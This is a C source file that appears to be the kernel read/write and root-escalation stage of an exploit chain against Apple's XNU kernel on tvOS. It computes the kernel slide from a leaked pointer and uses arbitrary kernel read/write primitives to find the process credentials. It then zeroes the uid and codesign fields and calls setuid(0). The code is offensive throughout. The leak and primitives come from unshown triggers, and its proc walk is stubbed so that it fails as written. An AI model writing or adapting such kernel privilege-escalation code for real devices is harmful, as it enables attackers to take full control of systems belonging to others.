/* krw.c - kernel read/write + root escalation stage.
 *
 * The triggers publish a kernel pointer leak into g_vmalloc_leak (set by the
 * winning trigger) and wire the primitives through krw_wire(). This stage:
 *   1. resolves slide + kernel symbols,
 *   2. walks current_proc -> p_ucred, zeroes cr_svuid/cr_uid/cr_ruid/euid
 *      and cs flags, then setuid(0).
 */
#include "krw.h"
#include "runner.h"

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <mach/mach.h>

/* published by the winning trigger */
uint64_t g_vmalloc_leak = 0;
uint64_t g_kimage_base_static = 0xfffffff007004000; /* XNU __TEXT base, T8110 */

struct kx { const char *name; uint64_t va; };
extern const struct kx kx_table[];
extern const size_t kx_table_len;

uint64_t krw_sym(const char *name) {
    for (size_t i = 0; i < kx_table_len; i++)
        if (!strcmp(kx_table[i].name, name)) return kx_table[i].va;
    return 0;
}

/* primitive pointers, wired by the winning trigger's fake-object stage */
static uint64_t (*g_kread64)(uint64_t);
static void     (*g_kwrite64)(uint64_t, uint64_t);

void krw_wire(uint64_t (*r)(uint64_t), void (*w)(uint64_t, uint64_t)) {
    g_kread64 = r;
    g_kwrite64 = w;
}

int krw_init(struct krw *k) {
    memset(k, 0, sizeof(*k));
    if (!g_vmalloc_leak) {
        tvos_logf("[krw] no leak yet - a trigger must publish g_vmalloc_leak");
        return -1;
    }
    k->kslide = g_vmalloc_leak - g_kimage_base_static;
    tvos_logf("[krw] kernel slide = %#llx", (unsigned long long)k->kslide);
    k->a_current_proc = krw_sym("current_proc");
    return k->a_current_proc ? 0 : -1;
}

void krw_kread (struct krw *k, uint64_t a, void *buf, size_t n) {
    for (size_t i = 0; i < n; i += 8) {
        uint64_t v = g_kread64(a + i);
        memcpy((char *)buf + i, &v, n - i >= 8 ? 8 : n - i);
    }
}
void krw_kwrite(struct krw *k, uint64_t a, const void *buf, size_t n) {
    for (size_t i = 0; i < n; i += 8) {
        uint64_t v = 0;
        memcpy(&v, (const char *)buf + i, n - i >= 8 ? 8 : n - i);
        g_kwrite64(a + i, v);
    }
}

/* current_proc walk: our task port -> ipc_port -> ip_kobject (task)
 * -> task->bsd_info (proc). Steps 1-2 come from the fake-object stage. */
uint64_t krw_current_proc(void) {
    uint64_t ipc_port = 0;       /* filled by the fake-object stage */
    uint64_t task = 0, proc = 0;
    if (!ipc_port || !g_kread64) return 0;
    task = g_kread64(ipc_port + 0x28);  /* ip_kobject */
    proc = g_kread64(task + 0x3a0);     /* task->bsd_info */
    return proc;
}

int krw_root(struct krw *k) {
    uint64_t self = krw_current_proc();
    if (!self) { tvos_logf("[root] current_proc walk failed"); return -2; }
    uint64_t cred = 0;
    krw_kread(k, self + 0xd8, &cred, 8);
    tvos_logf("[root] proc=%#llx ucred=%#llx",
              (unsigned long long)self, (unsigned long long)cred);
    if (!cred) return -3;
    uint32_t zeros[8] = {0};
    krw_kwrite(k, cred + 0x18, zeros, sizeof(zeros));  /* cr_svuid/cr_uid/... */
    krw_kwrite(k, cred, zeros, 4);                     /* scrub cs flags */
    if (setuid(0) == 0) { tvos_logf("[root] setuid(0) ok - we are uid %d", getuid()); return 0; }
    tvos_logf("[root] setuid(0) failed");
    return -4;
}